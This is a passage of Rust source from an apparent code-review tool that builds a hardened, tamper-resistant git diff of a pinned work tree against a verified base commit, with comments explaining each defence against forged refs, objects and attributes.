    let out = git_cmd(dir, &["init", "-q", "--template="])
        .output()
        .context("running `git init` for the scan's view")?;
    anyhow::ensure!(
        out.status.success(),
        "`git init` failed: {}",
        String::from_utf8_lossy(&out.stderr).trim()
    );
    Ok(())
}

/// A git command in the scan's view (`scrub::View`): audited, hooks-off, with replace refs, grafts and
/// lazy fetches off ([`git_cmd_unreplaced`]). The view holds no refs and only the objects its
/// alternates name, so every answer is about the object ids it is given.
///
/// # Errors
/// A subcommand outside [`SAFE_SUBCOMMANDS`], or the view's config refused by the audit.
pub(crate) fn scrub_view_cmd(view: &Path, args: &[&str]) -> Result<Command> {
    checked(view, args)?;
    Ok(git_cmd_unreplaced(view, args))
}

/// `git ls-remote --heads --tags --refs -- <url>`, asked from the scan's view: what the server the
/// push is about to reach already holds, on the server's own word. `url` is the one git gave the
/// pre-push hook, so it reaches only that server. Network protocols are held to https, ssh and a
/// local `file` remote (`GIT_ALLOW_PROTOCOL` outranks every `protocol.*` setting, and git's `ext::`
/// transport is never allowed); the view's config is git's own, so no repository setting rewrites the
/// URL or names a program; no prompt.
///
/// # Errors
/// `git` cannot be run, or the view's config is refused.
pub(crate) fn scrub_ls_remote(view: &Path, url: &str) -> Result<std::process::Output> {
    let args = [
        "-c",
        "protocol.allow=never",
        "-c",
        "protocol.https.allow=always",
        "-c",
        "protocol.ssh.allow=always",
        "-c",
        "protocol.file.allow=always",
        "ls-remote",
        "--heads",
        "--tags",
        "--refs",
        "--",
        url,
    ];
    checked(view, &args)?;
    git_cmd(view, &args)
        .env("GIT_ALLOW_PROTOCOL", "https:ssh:file")
        .env("GIT_TERMINAL_PROMPT", "0")
        .env("GCM_INTERACTIVE", "never")
        .stdin(std::process::Stdio::null())
        .output()
        .context("running `git ls-remote`")
}

/// The base a run request's diff is read against: the default branch of the repository's `origin`,
/// when that remote is one the operator trusts (the clean clone's, or one in `trusted`), verified on
/// the host — asked of the remote itself (`ls-remote`), or, when that fails, read from
/// `clone`, a clone of the same remote the dev container cannot write (Code Factory's own, for jkb).
/// Never `refs/remotes/origin/*` in the request repository: that is in `.git/`, which the container
/// can write, and pointing it at `HEAD` would make the diff show nothing.
///
/// `Ok(None)` when `dir` is in no repository.
///
/// # Errors
/// [`BaseUnverified`] naming why no base could be verified (no remote, an unaskable URL, the network
/// down and no clone of it); the audit's refusal; git not running.
pub fn trusted_base(
    dir: &Path,
    clone: Option<&Path>,
    trusted: &[String],
) -> Result<Option<TrustedBase>> {
    trusted_base_with(dir, clone, trusted, true)
}

/// [`trusted_base`] without the network: the remote is never asked, so the answer is the clean
/// clone's `origin/main` ([`BaseSource::Clone`]) or unverified. What Code Factory prepares a
/// preview against in the background — background work never makes a network call, which could
/// prompt for a passphrase or a confirming ssh agent with nobody watching — and the base is asked
/// live, with [`trusted_base`], when the operator opens the review.
///
/// # Errors
/// As [`trusted_base`].
pub fn trusted_base_offline(
    dir: &Path,
    clone: Option<&Path>,
    trusted: &[String],
) -> Result<Option<TrustedBase>> {
    trusted_base_with(dir, clone, trusted, false)
}

/// The tip of `branch` on the same trusted remote [`trusted_base`] reads the default branch of, read
/// the same way: asked of the remote (`ls-remote` of `refs/heads/<branch>`), or, when it does not
/// answer (or `ask_remote` is false), the clean clone's `refs/remotes/origin/<branch>`. Never this
/// repository's own refs. `ref_name` is `refs/heads/<branch>`.
///
/// `Ok(None)` when `dir` is in no repository.
///
/// # Errors
/// As [`trusted_base`]; and [`BranchAbsent`] when the remote answered and has no such branch.
pub fn trusted_branch(
    dir: &Path,
    clone: Option<&Path>,
    trusted: &[String],
    ask_remote: bool,
    branch: &str,
) -> Result<Option<TrustedBase>> {
    valid_ref(branch)?;
    trusted_ref(dir, clone, trusted, ask_remote, Some(branch))
}

fn trusted_base_with(
    dir: &Path,
    clone: Option<&Path>,
    trusted: &[String],
    ask_remote: bool,
) -> Result<Option<TrustedBase>> {
    trusted_ref(dir, clone, trusted, ask_remote, None)
}

/// The one reader behind [`trusted_base`] and [`trusted_branch`]: the trust check, then the remote,
/// then the clean clone. `branch` is `None` for the remote's default branch.
fn trusted_ref(
    dir: &Path,
    clone: Option<&Path>,
    trusted: &[String],
    ask_remote: bool,
    branch: Option<&str>,
) -> Result<Option<TrustedBase>> {
    if root(dir)?.is_none() {
        return Ok(None);
    }
    let Some(url) = origin_url(dir)? else {
        return Err(BaseUnverified(format!(
            "{} has no `origin` remote to verify a base against",
            dir.display()
        ))
        .into());
    };
    // The remote is the repository's own config, which a repository the container made names
    // freely: a remote it controls, whose HEAD equals the pinned tree, would be an empty diff
    // labelled verified. So only a remote the operator trusts is asked — the clean clone's, or one
    // listed in `trusted` — and nothing is sent over the network for any other.
    let clone_url = match clone {
        Some(c) if root(c)?.is_some() => origin_url(c)?,
        _ => None,
    };
    if !trusted
        .iter()
        .chain(clone_url.iter())
        .any(|t| same_remote(t, &url))
    {
        return Err(BaseUnverified(format!(
            "remote chosen by the repository: {url} is neither the clean clone's remote nor in \
             ~/.jkb/trusted-remotes"
        ))
        .into());
    }
    let asked: anyhow::Error = if ask_remote {
        let answer = match branch {
            None => ls_remote_head(dir, &url),
            Some(b) => ls_remote_branch(dir, &url, b).map(|sha| (sha, format!("refs/heads/{b}"))),
        };
        match answer {
            Ok((sha, ref_name)) => {
                return Ok(Some(TrustedBase {
                    sha,
                    ref_name,
                    source: BaseSource::LsRemote,
                    url,
                    fetched_at_ms: None,
                    remote_error: None,
                }))
            }
            Err(e) if e.is::<BaseUnverified>() => e,
            Err(e) => return Err(e),
        }
    } else {
        BaseUnverified(format!(
            "{url} was not asked (offline), and no clean clone of it has an `origin/{}`",
            branch.unwrap_or("main")
        ))
        .into()
    };
    // The clone's default branch is taken to be `main`, as it always has been here.
    let name = branch.unwrap_or("main");
    if let Some(clone) = clone {
        if clone_url.as_deref().is_some_and(|c| same_remote(c, &url)) {
            if let Some(sha) = git(
                clone,
                &[
                    "rev-parse",
                    "--verify",
                    "--quiet",
                    &format!("refs/remotes/origin/{name}^{{commit}}"),
                ],
            )?
            .filter(|s| is_oid(s))
            {
                return Ok(Some(TrustedBase {
                    sha,
                    ref_name: format!("refs/heads/{name}"),
                    source: BaseSource::Clone,
                    url,
                    fetched_at_ms: last_fetch_ms(clone)?,
                    remote_error: ask_remote.then(|| format!("{asked:#}")),
                }));
            }
        }
    }
    Err(asked)
}

/// When the clone at `clone` last fetched: its `FETCH_HEAD`'s modification time, in ms since the
/// epoch. `None` when it has never fetched (a fresh clone writes no `FETCH_HEAD`) or the time
/// cannot be read — a label for the operator, never a reason to refuse anything.
fn last_fetch_ms(clone: &Path) -> Result<Option<u64>> {
    let Some(path) = git(
        clone,
        &[
            "rev-parse",
            "--path-format=absolute",
            "--git-path",
            "FETCH_HEAD",
        ],
    )?
    else {
        return Ok(None);
    };
    Ok(std::fs::symlink_metadata(path)
        .ok()
        .filter(std::fs::Metadata::is_file)
        .and_then(|m| m.modified().ok())
        .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
        .and_then(|d| u64::try_from(d.as_millis()).ok()))
}

/// What a run request's diff showed: the pinned tree against a verified base.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct TreeDiff {
    /// The repository's top level.
    pub top: PathBuf,
    /// The base commit, as asked.
    pub base: String,
    /// The pin of the tree diffed — every byte of it re-read and held to the walk's digest.
    pub pin: jkb_core::exec::TreePin,
    /// Every changed path and its status letter (`git diff --name-status`), complete up to
    /// [`MAX_DIFF_FILES`]: what a truncated patch cannot hide.
    pub files: Vec<(String, String)>,
    pub files_truncated: bool,
    /// The patch, up to the cap it was asked for.
    pub patch: String,
    pub truncated: bool,
    /// For the program asked about (`program`): whether it is one of the pinned paths. One that is
    /// not — under an ignored directory, say — can change between the preview and Run unnoticed.
    pub program_pinned: Option<bool>,
}

/// The status [`tree_diff`] lists a path with when the base tracks it and the work tree has it, but
/// the rules ignore it: outside the pin, so not diffed.
pub const IGNORED_STATUS: &str = "I";

/// The most changed paths [`tree_diff`] lists.
pub const MAX_DIFF_FILES: usize = 10_000;

/// [`tree_diff`]'s refusal when the tree moved while it was being diffed.
#[derive(Debug)]
pub struct TreeMoved(pub String);

impl std::fmt::Display for TreeMoved {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.0)
    }
}

impl std::error::Error for TreeMoved {}

/// The diff's own bare repository, in which nothing of the request repository takes part but the
/// objects `index-pack` named by their own hash and the bytes the pin's walk read. Deleted with the
/// guard.
struct DiffRepo {
    dir: PathBuf,
}

impl DiffRepo {
    fn new(sha256: bool) -> Result<Self> {
        Self::made("jkb-exec-diff", true, sha256)
    }

    /// A throwaway repository with a work tree, for [`pin_commit`]'s checkout.
    fn with_work_tree(sha256: bool) -> Result<Self> {
        Self::made("jkb-exec-pin", false, sha256)
    }

    fn made(prefix: &str, bare: bool, sha256: bool) -> Result<Self> {
        let token = jkb_core::roles::fresh_token().map_err(|e| anyhow::anyhow!("{e}"))?;
        let name: String = token
            .chars()
            .filter(char::is_ascii_alphanumeric)
            .take(24)
            .collect();
        let dir = std::env::temp_dir().join(format!("{prefix}-{name}"));
        fs::create_dir(&dir).with_context(|| format!("creating {}", dir.display()))?;
        let repo = Self { dir };
        let format = if sha256 {
            "--object-format=sha256"
        } else {
            "--object-format=sha1"
        };
        let mut init = vec!["init", "-q"];
        if bare {
            init.push("--bare");
        }
        init.push(format);
        // Not through `checked`: the directory is not a repository until this runs, and it is ours.
        let out = git_cmd(&repo.dir, &init)
            .output()
            .context("running `git init` for the diff")?;
        anyhow::ensure!(
            out.status.success(),
            "`git init` failed: {}",
            String::from_utf8_lossy(&out.stderr).trim()
        );
        Ok(repo)
    }

    /// A git command here, audited and hooks-off, with no attributes and no replace refs. A bare
    /// repository's tree-to-tree diff reads no in-tree `.gitattributes` (measured, git 2.51.1, by
    /// `the_diff_cannot_be_hidden_by_attributes_ignores_or_replace_refs`); `GIT_ATTR_SOURCE` at the
    /// empty tree also overrides an `attr.tree` in the operator's global config.
    fn cmd(&self, args: &[&str], sha256: bool) -> Result<Command> {
        checked(&self.dir, args)?;
        let mut cmd = git_cmd_unreplaced(&self.dir, args);
        cmd.env(
            "GIT_ATTR_SOURCE",
            if sha256 {
                EMPTY_TREE_SHA256
            } else {
                EMPTY_TREE_SHA1
            },
        )
        .env("GIT_CONFIG_NOSYSTEM", "1");
        Ok(cmd)
    }
}

impl Drop for DiffRepo {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.dir);
    }
}

/// Copy `base` and every object its tree reaches from the repository at `source` into `repo`:
/// `rev-list | pack-objects` there, `index-pack --fsck-objects` here (`--strict` also wants the parents, which are not copied). Whether `base` arrived is asked
/// afterwards, of `repo`, where an object exists only under the name its bytes hash to — so a
/// forged loose object, a planted pack or a replace ref in `source` makes the base absent, never
/// different.
fn import_base(repo: &DiffRepo, source: &Path, base: &str, sha256: bool) -> Result<bool> {
    let list_args = [
        "rev-list",
        "--objects",
        "--no-walk",
        "--no-object-names",
        base,
    ];
    if !import_listed(repo, source, &list_args, sha256)? {
        return Ok(false);
    }
    has_commit(repo, base, sha256)
}

/// Whether `oid` is a commit in `repo` — asked there, where every object has the name its bytes
/// hash to.
fn has_commit(repo: &DiffRepo, oid: &str, sha256: bool) -> Result<bool> {
    let peeled = format!("{oid}^{{commit}}");
    let found = repo
        .cmd(&["rev-parse", "--verify", "--quiet", &peeled], sha256)?
        .output()
        .context("running `git rev-parse` for the base")?;
    Ok(found.status.success() && String::from_utf8_lossy(&found.stdout).trim() == oid)
}

/// Run `list_args` (a `rev-list` printing one object id per line) in `source`, replace refs and lazy
/// fetches off, and copy what it names into `repo` ([`pack_into`]). `false` when the list fails or
/// is empty, or the copy fails.
fn import_listed(repo: &DiffRepo, source: &Path, list_args: &[&str], sha256: bool) -> Result<bool> {
    use std::process::Stdio;
    checked(source, list_args)?;
    let listed = git_cmd_unreplaced(source, list_args)
        .stdin(Stdio::null())
        .stderr(Stdio::null())
        .output()
        .context("running `git rev-list` for the base")?;
    if !listed.status.success() || listed.stdout.is_empty() {
        return Ok(false);
    }
    pack_into(repo, source, listed.stdout, sha256)
}

/// Copy the objects `list` names (one id per line) from `source` into `repo`: `pack-objects` there,
/// `index-pack --fsck-objects` here, which names every object by the hash of its own bytes. Whether
/// a particular object arrived is for the caller to ask of `repo`, never of `source`.
fn pack_into(repo: &DiffRepo, source: &Path, list: Vec<u8>, sha256: bool) -> Result<bool> {
    use std::io::Write as _;
    use std::process::Stdio;
    let pack_args = ["pack-objects", "--stdout", "-q"];
    checked(source, &pack_args)?;
    let mut pack = git_cmd_unreplaced(source, &pack_args)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .context("running `git pack-objects` for the base")?;
    let mut stdin = pack.stdin.take().context("pack-objects' stdin")?;
    let writer = std::thread::spawn(move || stdin.write_all(&list));
    let pack_out = pack.stdout.take().context("pack-objects' stdout")?;
    let index = repo
        .cmd(&["index-pack", "--stdin", "--fsck-objects"], sha256)?
        .stdin(Stdio::from(pack_out))
        .stdout(Stdio::null())
        .stderr(Stdio::piped())
        .output()
        .context("running `git index-pack` for the base")?;
    let packed = pack.wait().context("waiting for `git pack-objects`")?;
    let _ = writer.join();
    Ok(packed.success() && index.status.success())
}

/// A path as `fast-import` reads one: always quoted, C-style, every byte that is not printable
/// ASCII (and `"`, `\`) as an octal escape — so no path can end its line or start a command.
fn fast_import_path(path: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(path.len() + 2);
    out.push(b'"');
    for &b in path {
        if b == b'"' || b == b'\\' || !(0x20..0x7f).contains(&b) {
            out.extend_from_slice(format!("\\{b:03o}").as_bytes());
        } else {
            out.push(b);
        }
    }
    out.push(b'"');
    out
}

/// A writer that hashes what passes through it.
struct Tee<'a, W> {
    inner: &'a mut W,
    hasher: blake3::Hasher,
}

impl<W: std::io::Write> std::io::Write for Tee<'_, W> {
    fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
        let n = self.inner.write(buf)?;
        self.hasher.update(&buf[..n]);
        Ok(n)
    }
    fn flush(&mut self) -> std::io::Result<()> {
        self.inner.flush()
    }
}

/// One regular file's `data` command for `fast-import`: its bytes, read without following a link,
/// streamed through a hash held to `digest` (the walk's) — [`TreeMoved`] if they differ.
fn feed_file(out: &mut impl std::io::Write, abs: &Path, digest: &[u8]) -> Result<()> {
    use rustix::fs::{Mode, OFlags};
    let moved = || TreeMoved(format!("{} changed while it was diffed", abs.display()));
    let fd = rustix::fs::open(
        abs,
        OFlags::RDONLY | OFlags::NOFOLLOW | OFlags::NONBLOCK | OFlags::CLOEXEC,
        Mode::empty(),
    )
    .map_err(|_| moved())?;
    let mut file = fs::File::from(fd);
    let meta = file.metadata()?;
    if !meta.is_file() {
        return Err(moved().into());
    }
    let size = meta.len();
    out.write_all(format!("\ndata {size}\n").as_bytes())?;
    let mut hashing = Tee {
        inner: out,
        hasher: blake3::Hasher::new(),
    };
    let copied = std::io::copy(&mut std::io::Read::take(&mut file, size), &mut hashing)?;
    if copied != size || hashing.hasher.finalize().as_bytes().as_slice() != digest {
        return Err(moved().into());
    }
    Ok(())
}

/// Feed the pinned tree to `fast-import` as one commit on `refs/jkb/pinned`: each entry's bytes
/// read again without following a link, each held to the digest the walk took. A file that changed
/// in between refuses the diff ([`TreeMoved`]) rather than showing bytes the pin did not cover.
fn import_pinned(repo: &DiffRepo, tree: &PinnedTree, sha256: bool) -> Result<()> {
    use std::io::Write as _;
    use std::os::unix::ffi::OsStrExt as _;
    use std::process::Stdio;
    let mut child = repo
        .cmd(&["fast-import", "--quiet", "--done"], sha256)?
        .stdin(Stdio::piped())
        .stdout(Stdio::null())
        .stderr(Stdio::piped())
        .spawn()
        .context("running `git fast-import` for the pinned tree")?;
    let mut stdin = child.stdin.take().context("fast-import's stdin")?;
    let fed: Result<()> = (|| {
        stdin.write_all(b"commit refs/jkb/pinned\ncommitter jkb <jkb> 0 +0000\ndata 0\n")?;
        // Every `.gitignore` the walk applied is in the tree, even one its own rules ignore, so a
        // rule that hides a change is itself shown as a change.
        let pinned: std::collections::HashSet<&[u8]> =
            tree.entries.iter().map(|(p, _, _)| p.as_slice()).collect();
        for (path, bytes) in &tree.gitignores {
            if pinned.contains(path.as_slice()) {
                continue;
            }
            stdin.write_all(b"M 100644 inline ")?;
            stdin.write_all(&fast_import_path(path))?;
            stdin.write_all(format!("\ndata {}\n", bytes.len()).as_bytes())?;
            stdin.write_all(bytes)?;
            stdin.write_all(b"\n")?;
        }
        for (path, kind, digest) in &tree.entries {
            let abs = tree.top.join(std::ffi::OsStr::from_bytes(path));
            let mode = match kind {
                PinKind::File => "100644",
                PinKind::Exec => "100755",
                PinKind::Link => "120000",
            };
            stdin.write_all(format!("M {mode} inline ").as_bytes())?;
            stdin.write_all(&fast_import_path(path))?;
            if *kind == PinKind::Link {
                let target =
                    fs::read_link(&abs).with_context(|| format!("reading {}", abs.display()))?;
                let target = target.as_os_str().as_bytes();
                if target != digest.as_slice() {
                    return Err(TreeMoved(format!(
                        "{} changed while it was diffed",
                        abs.display()
                    ))
                    .into());
                }
                stdin.write_all(format!("\ndata {}\n", target.len()).as_bytes())?;
                stdin.write_all(target)?;
            } else {
                feed_file(&mut stdin, &abs, digest)?;
            }
            stdin.write_all(b"\n")?;
        }
        stdin.write_all(b"\ndone\n")?;
        Ok(())
    })();
    drop(stdin);
    let out = child
        .wait_with_output()
        .context("waiting for `git fast-import`")?;
    fed.map_err(|e| {
        if e.is::<TreeMoved>() {
            e
        } else {
            e.context(format!(
                "feeding `git fast-import`: {}",
                String::from_utf8_lossy(&out.stderr).trim()
            ))
        }
    })?;
    anyhow::ensure!(
        out.status.success(),
        "`git fast-import` failed: {}",
        String::from_utf8_lossy(&out.stderr).trim()
    );
    Ok(())
}

/// Read at most `max` bytes of `child`'s stdout, then stop it: whether there was more.
fn read_capped(mut child: std::process::Child, max: usize) -> Result<(Vec<u8>, bool)> {
    use std::io::Read as _;
    let mut stdout = child.stdout.take().context("the diff's stdout")?;
    let mut buf = Vec::new();
    let cap = u64::try_from(max).unwrap_or(u64::MAX).saturating_add(1);
    (&mut stdout).take(cap).read_to_end(&mut buf)?;
    let truncated = buf.len() > max;
    if truncated {
        buf.truncate(max);
        let _ = child.kill();
    }
    drop(stdout);
    let status = child.wait().context("waiting for `git diff`")?;
    anyhow::ensure!(
        truncated || status.success(),
        "`git diff` failed ({status})"
    );
    Ok((buf, truncated))
}

/// The most bytes of `git diff --name-status -z` [`tree_diff`] reads.
const NAMES_MAX_BYTES: usize = 16 * 1024 * 1024;

/// One `(status, path)` of `git diff --name-status -z`.
type NamePair<'a> = (&'a [u8], &'a [u8]);

/// `--name-status -z` output as `(status, path)` pairs, and whether the list is incomplete: when the
/// read was `cut` at its cap, the last field may be a fragment, so everything after the last NUL is
/// dropped, and an unpaired status with it.
fn parse_name_status(names: &[u8], cut: bool) -> (Vec<NamePair<'_>>, bool) {
    let whole = if cut {
        names
            .iter()
            .rposition(|b| *b == 0)
            .map_or(&names[..0], |at| &names[..at])
    } else {
        names
    };
    let mut fields = whole.split(|b| *b == 0).filter(|f| !f.is_empty());
    let mut pairs = Vec::new();
    while let (Some(status), Some(path)) = (fields.next(), fields.next()) {
        pairs.push((status, path));
    }
    (pairs, cut)
}

/// Whether `path` (from the top), which the base tracks and the pinned tree lacks, is outside the
/// pin rather than deleted: the walk judged it or a directory above it ignored, every directory on
/// the way down is a real directory (never a link), and it is on disk as a file or a link — never a
/// directory, whose contents are what the diff must show.
fn outside_the_pin(tree: &PinnedTree, path: &[u8]) -> bool {
    use std::os::unix::ffi::OsStrExt as _;
    let mut judged = tree.ignored.contains(path);
    let mut at = tree.top.clone();
    let parts: Vec<&[u8]> = path.split(|b| *b == b'/').collect();
    for (n, part) in parts.iter().enumerate() {
        at.push(std::ffi::OsStr::from_bytes(part));
        let Ok(meta) = fs::symlink_metadata(&at) else {
            return false;
        };
        let last = n + 1 == parts.len();
        if last {
            if meta.is_dir() {
                return false;
            }
        } else {
            if !meta.is_dir() {
                return false;
            }
            judged = judged || tree.ignored.contains(&parts[..=n].join(&b'/'));
        }
    }
    judged
}

/// Whether `path` (absolute) is one of `tree`'s pinned paths.
fn is_pinned(tree: &PinnedTree, path: &Path) -> bool {
    use std::os::unix::ffi::OsStrExt as _;
    path.strip_prefix(&tree.top).is_ok_and(|rel| {
        let rel = rel.as_os_str().as_bytes();
        tree.entries
            .iter()
            .any(|(pinned, _, _)| pinned.as_slice() == rel)
    })
}

mod behind;
pub use behind::{containment, Containment, NoAnswer};

mod code;
#[cfg(test)]
pub use code::CodeChange;
pub use code::{
    code_branches, code_changes, code_file, code_worktrees, CodeBranches, CodeChanges, CodeFile,
    CodeWorktree, PrLookup, Side,
};
#[cfg(test)]
pub use code::{
    BranchExists, BranchFacts, BranchHistory, BranchMerged, BranchPr, BranchTrunk, MergeEvidence,
};

/// The options every diff in a [`DiffRepo`] runs with: no external driver and no textconv (which
/// would run a program), no colour, and fixed prefixes.
const DIFF_COMMON: [&str; 5] = [
    "--no-ext-diff",
    "--no-textconv",
    "--no-color",
    "--src-prefix=a/",
    "--dst-prefix=b/",
];

/// Import `base` into `repo` from the first of `sources` that has it whole ([`import_base`]).
///
/// # Errors
/// None of them has it (or its objects do not match their names); git failing.
fn import_base_from(repo: &DiffRepo, sources: &[PathBuf], base: &str, sha256: bool) -> Result<()> {
    for source in sources {
        if import_base(repo, source, base, sha256)? {
            return Ok(());
        }
    }
    anyhow::bail!(
        "the base {base} is not in {} (or its objects do not match their names): fetch it on \
         the host",
        sources
            .iter()
            .map(|p| p.display().to_string())
            .collect::<Vec<_>>()
            .join(", ")
    )
}

/// What [`pinned_names`] read: every changed path with its status, and the paths outside the pin.
struct PinnedNames {
    /// `(status, path)`, `--no-renames`, at most [`MAX_DIFF_FILES`].
    files: Vec<(String, String)>,
    files_truncated: bool,
    /// Each path listed [`IGNORED_STATUS`] that is UTF-8, as an exclude pathspec for a later diff.
    outside: Vec<String>,
    /// Each path listed [`IGNORED_STATUS`], as bytes.
    outside_paths: std::collections::HashSet<Vec<u8>>,
}

/// `base` against the pinned tree in `repo` (both already imported), path by path, `--no-renames`.
///
/// A path the base has and the pinned tree lacks is not deleted when the pin's own walk judged it
/// (or a directory above it) ignored and it is still on disk as a file or a link, reached through
/// real directories only: it is outside the pin. It is listed as `I`, and a diff that would show it
/// removed leaves that exact path out ([`PinnedNames::outside`]). Anything else — a file replaced by
/// a directory, a path behind a parent that is now a link — stays `D`, and what replaced it is shown.
///
/// A path in `held_out` listed `A` is left out of [`PinnedNames::files`] and not counted toward
/// its cap: the Code tab's sandbox mask placeholders ([`code::SANDBOX_MASKS`]). [`tree_diff`] holds
/// nothing out, so a review lists every path its pin covers.
fn pinned_names(
    repo: &DiffRepo,
    tree: &PinnedTree,
    base: &str,
    sha256: bool,
    held_out: &std::collections::BTreeSet<String>,
) -> Result<PinnedNames> {
    let mut names_args = vec!["diff"];
    names_args.extend_from_slice(&DIFF_COMMON);
    names_args.extend_from_slice(&[
        "--name-status",
        "-z",
        "--no-renames",
        base,
        "refs/jkb/pinned",
    ]);
    let names = repo
        .cmd(&names_args, sha256)?
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::null())
        .spawn()
        .context("running `git diff --name-status`")?;
    let (names, names_cut) = read_capped(names, NAMES_MAX_BYTES)?;
    let (pairs, mut files_truncated) = parse_name_status(&names, names_cut);
    let mut files = Vec::new();
    let mut outside = Vec::new();
    let mut outside_paths = std::collections::HashSet::new();
    for (status, path) in pairs {
        if status == b"A" && std::str::from_utf8(path).is_ok_and(|p| held_out.contains(p)) {
            continue;
        }
        if files.len() == MAX_DIFF_FILES {
            files_truncated = true;
            break;
        }
        let mut status = String::from_utf8_lossy(status).into_owned();
        let shown = String::from_utf8_lossy(path).into_owned();
        if status == "D" && outside_the_pin(tree, path) {
            IGNORED_STATUS.clone_into(&mut status);
            outside_paths.insert(path.to_vec());
            if let Ok(p) = std::str::from_utf8(path) {
                outside.push(format!(":(exclude,literal){p}"));
            }
        }
        files.push((status, shown));
    }
    Ok(PinnedNames {
        files,
        files_truncated,
        outside,
        outside_paths,
    })
}

/// The diff a run request is reviewed with (the Executions design): the tree its pin covers — every
/// path the repository's own `.gitignore` files do not ignore, tracked or not, read by the pin's own
/// walk ([`pin_tree`]) — against `base`, a commit the host verified ([`trusted_base`]).
///
/// **Nothing in the request repository's `.git` decides what is shown.** The base's objects are
/// copied out of `objects_from` (the request repository first) into a throwaway repository where
/// `index-pack` names each by its own hash, so a forged object makes the base absent rather than
/// different; the work-tree side is the walk's bytes, each re-read without following a link and held
/// to the digest the pin took ([`TreeMoved`] otherwise); and the diff runs there, tree against tree,
/// `--no-ext-diff --no-textconv`, with attributes taken from the empty tree — so no `-diff` or
/// `diff=` attribute can turn a change into "Binary files differ" or run a driver. Every
/// `.gitignore` the walk applied is in the tree even when it ignores itself, so a rule that hides a
/// change is shown as one. A tracked file the rules ignore is outside the pin: it is listed with
/// [`IGNORED_STATUS`] and left out of the patch.
///
/// `program`, when given, is asked about: whether it is one of the pinned paths
/// ([`TreeDiff::program_pinned`]).
///
/// `Ok(None)` when `dir` is in no repository.
///
/// # Errors
/// The pin's own refusals ([`NotPinnable`]); [`TreeMoved`]; a `base` that is not a full object id or
/// is in none of `objects_from`; the audit's refusal; git failing.
pub fn tree_diff(
    dir: &Path,
    base: &str,
    objects_from: &[PathBuf],
    max: usize,
    program: Option<&Path>,
) -> Result<Option<TreeDiff>> {
    anyhow::ensure!(
        is_oid(base),
        "`{base}` is not a full object id: the base is a commit the host verified, never a name"
    );
    let Some(tree) = pin_tree(dir)? else {
        return Ok(None);
    };
    let sha256 = base.len() == 64;
    let repo = DiffRepo::new(sha256)?;
    let mut sources = vec![tree.top.clone()];
    sources.extend(objects_from.iter().cloned());
    import_base_from(&repo, &sources, base, sha256)?;
    import_pinned(&repo, &tree, sha256)?;
    let PinnedNames {
        files,
        files_truncated,
        outside,
        ..
    } = pinned_names(
        &repo,
        &tree,
        base,
        sha256,
        &std::collections::BTreeSet::new(),
    )?;
    // `--text`: one NUL byte would otherwise turn a script's hunk into "Binary files differ" while
    // a shell still runs every line of it. Every renderer escapes control bytes.
    let mut patch_args = vec!["diff", "--text"];
    patch_args.extend_from_slice(&DIFF_COMMON);
    patch_args.extend_from_slice(&[base, "refs/jkb/pinned"]);
    if !outside.is_empty() {
        patch_args.extend_from_slice(&["--", "."]);
        patch_args.extend(outside.iter().map(String::as_str));
    }
    let patch = repo
        .cmd(&patch_args, sha256)?
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::null())
        .spawn()
        .context("running `git diff`")?;
    let (patch, truncated) = read_capped(patch, max)?;
    let program_pinned = program.map(|p| is_pinned(&tree, p));
    Ok(Some(TreeDiff {
        program_pinned,
        top: tree.top,
        base: base.to_owned(),
        pin: tree.pin,
        files,
        files_truncated,
        patch: String::from_utf8_lossy(&patch).into_owned(),
        truncated,
    }))
}

/// The pin a clean checkout of `commit` has (the Executions design's `base` pin mode): what a chain
/// step that runs after a step that changes the tree is pinned to at Run, and what the step's
/// directory must pin to exactly when it begins.
///
/// `commit` and every object its tree reaches are copied out of the first of `sources` that has them
/// into a throwaway repository, where `index-pack --fsck-objects` names each by its own hash — so a
/// forged object in a source makes the commit absent, never different, as [`tree_diff`]'s import
/// does. The commit is checked out there (detached, so `HEAD` labels it) and the checkout is pinned
/// with the same walk as any directory ([`pin_tree`]). A live directory pins equal to this only when
/// it is exactly a clean checkout of `commit`: `HEAD` at it, no tracked change, and no untracked file
/// the ignore rules do not ignore.
///
/// # Errors
/// A `commit` that is not a full object id or is in none of `sources` (or whose objects do not match
/// their names); the pin's own refusals; git failing.
pub fn pin_commit(commit: &str, sources: &[PathBuf]) -> Result<jkb_core::exec::TreePin> {
    anyhow::ensure!(
        is_oid(commit),
        "`{commit}` is not a full object id: a base pin is of a commit the host verified, never a name"
    );
    let sha256 = commit.len() == 64;
    let repo = DiffRepo::with_work_tree(sha256)?;
    import_base_from(&repo, sources, commit, sha256)?;
    let args = ["checkout", "--detach", commit];
    checked(&repo.dir, &args)?;
    let out = git_cmd_unreplaced(&repo.dir, &args)
        .output()
        .context("running `git checkout` of the base")?;
    anyhow::ensure!(
        out.status.success(),
        "`git checkout` of the base failed: {}",
        String::from_utf8_lossy(&out.stderr).trim()
    );
    let tree = pin_tree(&repo.dir)?
        .with_context(|| format!("the checkout of {commit} is in no repository"))?;
    anyhow::ensure!(
        tree.pin.head == commit,
        "the checkout of {commit} is labelled {}",
        tree.pin.head
    );
    Ok(tree.pin)
}

/// Which ref to ask about when a branch exists both locally and on the remote. They can
/// disagree, and which answer is right depends on the question.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Prefer {
    /// The remote-tracking copy, falling back to the local branch. Right for "did this work
    /// ship?": after a merged pull request the local branch is often stale or gone, while
    /// `origin/<branch>` reflects what was actually merged.
    Remote,
    /// The local branch, falling back to the remote copy. Right for "is this branch spent?":
    /// a staging branch whose pushed copy merged, but which has since had another task landed
    /// onto it locally, still has commits to give.
    Local,
}

/// The ref that represents `branch` here — the local branch or its remote-tracking copy — or
/// `None` if neither exists. `prefer` decides which is asked for first (see [`Prefer`]).
///
/// The **one** implementation of "given a branch name, what ref may I hand to git for it". It
/// takes a branch name and hands back a *revision* — `close-merged` resolves one to decide whether
/// to tell the user a branch is gone, and `ahead_count` to have something it can count with. A second spelling of that question got written as a bare `has_branch`, which
/// only looks at `refs/heads/` — so a branch living solely on the remote, the ordinary state after
